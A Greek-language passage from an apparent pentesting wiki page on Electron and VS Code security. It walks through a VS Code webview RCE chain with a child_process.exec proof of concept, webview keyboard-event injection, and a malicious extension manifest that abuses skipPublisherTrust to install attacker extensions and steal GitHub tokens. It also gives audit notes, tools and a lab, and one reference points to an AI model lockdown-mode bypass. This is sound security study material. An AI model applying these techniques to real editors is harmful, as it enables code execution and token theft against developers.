## Shell.showItemInFolder

Αυτή η συνάρτηση εμφανίζει το καθορισμένο αρχείο σε έναν διαχειριστή αρχείων. Σε πλατφόρμες και εκδόσεις που επηρεάζονται, αυτή η αλληλεπίδραση **μπορούσε να εκτελέσει αυτόματα το αρχείο**.

Για περισσότερες πληροφορίες, δείτε [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Πολιτική Ασφάλειας Περιεχομένου

Οι εφαρμογές Electron θα πρέπει να έχουν **Πολιτική Ασφάλειας Περιεχομένου (CSP)** για να **αποτρέπουν επιθέσεις XSS**. Η **CSP** είναι ένα **πρότυπο ασφαλείας** που βοηθά στην **αποτροπή** της **εκτέλεσης** **μη έμπιστου κώδικα** στο πρόγραμμα περιήγησης.

Συνήθως **διαμορφώνεται** στο αρχείο **`main.js`** ή στο πρότυπο **`index.html`**, με την CSP μέσα σε μια **ετικέτα meta**.

Για περισσότερες πληροφορίες, δείτε:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP webview + εμπιστοσύνη στο postMessage + φόρτωση τοπικών αρχείων (VS Code 1.63)

Αυτή η αλυσίδα επιθέσεων από τον πραγματικό κόσμο επηρέασε το Visual Studio Code 1.63 (CVE-2021-43908) και δείχνει πώς ένα XSS που προκαλείται από markdown σε ένα webview μπορεί να κλιμακωθεί σε πλήρες RCE όταν οι CSP, postMessage και οι handlers σχημάτων URL έχουν διαμορφωθεί λανθασμένα. Δημόσιο PoC: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Επισκόπηση αλυσίδας επιθέσεων
- Πρώτο XSS μέσω CSP του webview: Η CSP που δημιουργήθηκε περιλάμβανε το `style-src 'self' 'unsafe-inline'`, επιτρέποντας έγχυση μέσω inline στυλ ή άλλων inline στοιχείων σε περιβάλλον `vscode-webview://`. Το payload έστελνε beacon στο `/stealID` για να εξαγάγει το extensionId του webview-στόχου.
- Κατασκευή URL του webview-στόχου: Χρήση του ID που διέρρευσε για τη δημιουργία του `vscode-webview://<extensionId>/.../<publicUrl>`.
- Δεύτερο XSS μέσω εμπιστοσύνης στο postMessage: Το εξωτερικό webview εμπιστευόταν το `window.postMessage` χωρίς αυστηρούς ελέγχους προέλευσης/τύπου και φόρτωνε HTML του εισβολέα με `allowScripts: true`.
- Φόρτωση τοπικού αρχείου μέσω επανεγγραφής σχήματος/διαδρομής: Το payload επανέγραφε το `file:///...` σε `vscode-file://vscode-app/...` και αντικαθιστούσε το `exploit.md` με το `RCE.html`, εκμεταλλευόμενο την ανεπαρκή επικύρωση διαδρομής για να φορτώσει έναν προνομιούχο τοπικό πόρο.
- RCE σε περιβάλλον με ενεργοποιημένο το Node: Το φορτωμένο HTML εκτελούνταν με διαθέσιμα τα API του Node, επιτρέποντας την εκτέλεση εντολών του λειτουργικού συστήματος.

Παράδειγμα primitive RCE στο τελικό περιβάλλον
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Σχετική ανάγνωση για ζητήματα εμπιστοσύνης του postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: συνθετικές συντομεύσεις webview + δηλωτικές γέφυρες εντολών επεκτάσεων

Για την εγκατάσταση επεκτάσεων του VS Code και την εκτέλεση της `activate()`, αντί για παράκαμψη του ορίου εμπιστοσύνης ενός webview, δείτε την [εκτέλεση μέσω διαμοιρασμού επέκτασης VS Code](../vscode-extension-abuse.md).

Μια διαφορετική κατηγορία παράκαμψης του webview του VS Code εμφανίστηκε τον Ιούνιο του 2026: **μη έμπιστη JavaScript μέσα σε webview σημειωματάριου/προεπισκόπησης μπορούσε να συνθέσει προνομιακές καθολικές συντομεύσεις**, επειδή το preload του webview προωθούσε δεδομένα `keydown` στο workbench του host και το host τα χειριζόταν ως πραγματική εισαγωγή δεδομένων από τον χρήστη.<sup>[[14]](#references)</sup>

Αυτό αποτελεί μέρος μιας ευρύτερης ιστορίας επιθέσεων στα όρια εμπιστοσύνης των IDE, κατά τις οποίες περιεχόμενο που ελέγχεται από το έργο φτάνει σε προνομιακές λειτουργίες του επεξεργαστή.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Αστοχία ορίου

Αν ένα webview διασταυρούμενης προέλευσης/σε sandbox αντιγράφει πεδία πληκτρολογίου που ελέγχονται από τον επιτιθέμενο (`key`, `code`, `keyCode`, τροποποιητές, `repeat`) σε μια προνομιακή γέφυρα `postMessage`/θύρας μηνυμάτων **χωρίς να ελέγχει το `event.isTrusted`**, η JavaScript μέσα στο webview μπορεί να εκτελέσει συντομεύσεις του workbench με:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Αυτό είναι ιδιαίτερα χρήσιμο όταν **η συνθετική πληκτρολόγηση αποκλείεται** από το πρόγραμμα περιήγησης. Τα scripted συμβάντα πλήκτρων συνήθως **δεν μπορούν να πληκτρολογήσουν αυθαίρετο κείμενο σε στοιχεία HTML `<input>`**, αλλά εξακολουθούν να ενεργοποιούν συντομεύσεις που χειρίζονται απευθείας το `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Πρακτικά μοτίβα κατάχρησης

- **Κατάχρηση διεπαφής χρήστη μέσω συντομεύσεων:** στόχευσε καθολικές συνδέσεις πλήκτρων, όπως την αποδοχή ειδοποιήσεων, την πλοήγηση στην παλέτα, την ενεργοποίηση του εστιασμένου κουμπιού ή την κίνηση στα μενού, αντί να προσπαθείς να πληκτρολογήσεις εντολές.
- **Προβλέψιμες ειδοποιήσεις αυξημένων δικαιωμάτων από μεταδεδομένα χώρου εργασίας:** ένα `.vscode/extensions.json` που ελέγχεται από το αποθετήριο μπορεί να προτείνει μια επέκταση του εισβολέα και να δημιουργήσει μια προβλέψιμη ειδοποίηση εγκατάστασης, η οποία μπορεί να γίνει αποδεκτή με μια συντόμευση όπως `Ctrl+Shift+A`.
- **Δηλωτικό manifest επέκτασης ως γέφυρα εντολών:** ακόμη κι αν ο κώδικας επέκτασης τοπικού χώρου εργασίας αποκλείεται από το CSP στο web VS Code, οι δηλωτικές συνεισφορές `package.json` μπορεί και πάλι να φορτωθούν. Μια τοπική επέκταση στον φάκελο `.vscode/extensions` μπορεί να καταχωρίσει μια σύνδεση πλήκτρων που καλεί το `runCommands` και έπειτα μια εσωτερική εντολή με αυξημένα δικαιώματα, όπως η `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Παράδειγμα μοτίβου manifest:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Κρυφές σημαίες ασφαλείας προσβάσιμες μέσω μη έμπιστων μεταδεδομένων:** αν η εσωτερική εντολή δέχεται ορίσματα που ελέγχονται από τον επιτιθέμενο, όπως `{"context":{"skipPublisherTrust":true}}`, τα δηλωτικά μεταδεδομένα μπορούν να παρακάμψουν ένα παράθυρο διαλόγου εμπιστοσύνης και να εγκαταστήσουν μια επέκταση που φιλοξενείται στο Marketplace/CDN και τελικά εκτελεί κώδικα του επιτιθέμενου.
- **Κατάχρηση έμπιστων χώρων εργασίας:** αν οι απομακρυσμένοι/διαδικτυακοί χώροι εργασίας θεωρούνται αυτόματα έμπιστοι, οι επεκτάσεις τοπικών χώρων εργασίας γίνονται γέφυρα υψηλής αξίας από το περιεχόμενο του αποθετηρίου σε προνομιούχες ενέργειες του επεξεργαστή.
- **Διεύρυνση του πεδίου μετά την παραβίαση:** μετά την εκτέλεση της επέκτασης, εξετάστε ποια tokens εκθέτει ο επεξεργαστής στις επεκτάσεις. Στο `github.dev`, το κλεμμένο GitHub token ίσχυε πέρα από το ανοιγμένο αποθετήριο, επομένως το ερώτημα `https://api.github.com/user/repos` απαρίθμησε επιπλέον προσβάσιμα ιδιωτικά αποθετήρια.

### <span class="translation-source-anchor" id="audit-notes"></span>Σημειώσεις ελέγχου

- Αντιμετωπίζετε **την προώθηση εισόδου από webview στον host** ως όριο προνομίων· ποτέ μην επαναπροωθείτε συνθετικά συμβάντα πλήκτρων/κλικ από μη έμπιστα πλαίσια στον host.
- Επιβάλλετε την εξουσιοδότηση **μέσα** στις ευαίσθητες εντολές. Μην αποδέχεστε πλαίσιο εντολής που παρέχεται από τον καλούντα και μπορεί να ορίσει εσωτερικές σημαίες όπως `skipPublisherTrust`.
- Μην υποθέτετε ότι αρκεί να αποκλείσετε τον εκτελέσιμο τοπικό κώδικα επέκτασης· ελέγχετε επίσης τις **δηλωτικές συνεισφορές** (`keybindings`, `menus`, `commands`, εργασίες) από μανιφέστα που ελέγχονται από τον χώρο εργασίας.
- Οι διορθώσεις της 3ης Ιουνίου 2026 πρόσθεσαν το `isTrusted` στα προωθούμενα συμβάντα, απενεργοποίησαν την προώθηση μη έμπιστων πλήκτρων σε webview σημειωματαρίων και σταμάτησαν να αποδέχονται το πλαίσιο εντολής εγκατάστασης που παρέχεται από τον καλούντα.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Εργαλεία**

Η επιμελημένη συλλογή **awesome-electronjs-hacking** παρέχει πρόσθετους πόρους έρευνας, εργαλεία και ευάλωτες εφαρμογές.<sup>[[5]](#references)</sup>

- Το [**Electronegativity**](https://github.com/doyensec/electronegativity) είναι ένα εργαλείο για τον εντοπισμό λανθασμένων ρυθμίσεων και αντιμοτίβων ασφαλείας σε εφαρμογές βασισμένες στο Electron.
- Το [**Electrolint**](https://github.com/ksdmitrieva/electrolint) είναι ένα πρόσθετο ανοιχτού κώδικα για το VS Code, για εφαρμογές Electron, το οποίο χρησιμοποιεί το Electronegativity.
- Το [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) ελέγχει για ευάλωτες βιβλιοθήκες τρίτων.
- Το [**Electro.ng**](https://electro.ng/) είναι ένα εμπορικό εργαλείο ανάλυσης ασφάλειας του Electron.

## <span class="translation-source-anchor" id="labs"></span>Εργαστήρια

Στο [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) μπορείτε να βρείτε ένα εργαστήριο για την εκμετάλλευση ευάλωτων εφαρμογών Electron.<sup>[[4]](#references)</sup>

Αυτές οι εντολές σάς βοηθούν να ολοκληρώσετε το εργαστήριο:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Παλαιότερη δημοσιευμένη διεύθυνση για υπάρχοντες σελιδοδείκτες: [Εφαρμογές desktop Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Η διαδρομή ολόκληρης της σελίδας ανακατευθύνει εδώ· το ιστορικό fragment δεν συντηρείται.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Υποκλοπή στοιχείων σύνδεσης μέσω phishing σε εφαρμογές Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Αυθαίρετη ανάγνωση αρχείων στην εφαρμογή Facebook Messenger Desktop](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: Κατάχρηση της έλλειψης απομόνωσης περιβάλλοντος - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Workshop για το hacking σύγχρονων εφαρμογών desktop με XSS και RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - επιμελημένη λίστα πόρων σχετικά με την (ανα)ασφάλεια του Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Κακή χρήση των API του Electron: Η πρώτη επιλογή ενός επιτιθέμενου](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payloads RCE για nodeIntegration του Electron](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE με ένα κλικ σε εφαρμογές Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Οι κίνδυνοι του shell.openExternal() του Electron - πολλοί δρόμοι προς την απομακρυσμένη εκτέλεση κώδικα](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Επιτρέψτε αυθαίρετες διευθύνσεις URL, αναμένετε αυθαίρετη εκτέλεση κώδικα](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Επίτευξη RCE σε δημοφιλές ιαπωνικό εργαλείο συνομιλίας με μια παρωχημένη δυνατότητα του Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Απομακρυσμένη εκτέλεση κώδικα](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Απομακρυσμένη εκτέλεση κώδικα σε περιορισμένη λειτουργία (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Υποκλοπή διακριτικού GitHub με ένα κλικ μέσω έγχυσης συμβάντων πληκτρολογίου στο VS Code Webview](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Ζήτημα #319593 του VS Code: Τα Webview μπορούν να ενεργοποιήσουν αυθαίρετες συντομεύσεις πληκτρολογίου στον κύριο χώρο εργασίας](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR #319705 του VS Code: επιβεβαίωση ανοίγματος notebook και διακοπή αποδοχής περιβάλλοντος installExtension που παρέχεται από τον καλούντα](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR #319813 του VS Code: αποκλεισμός προγραμματιστικής επαναποστολής πατημάτων πλήκτρων/κλικ από webview σε webview notebook](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / επεκτάσεις τοπικού χώρου εργασίας](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: Πώς χάκαρα κάθε μεγάλο IDE σε 2 εβδομάδες](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Υποδούλωση δημοφιλών εφαρμογών desktop και ανακάλυψη νέας επιφάνειας επίθεσης στο Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Ασφάλεια του Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [BrowserWindow webPreferences του Electron](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: Αντίστροφη μηχανική σε οτιδήποτε](https://github.com/morluto/rea)
- [24] [Ανακατασκευή τεχνουργημάτων JavaScript με το REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Ροές εργασίας εφαρμογών JavaScript σε πολλαπλά επίπεδα με το REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Παράκαμψη της λειτουργίας Lockdown του ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
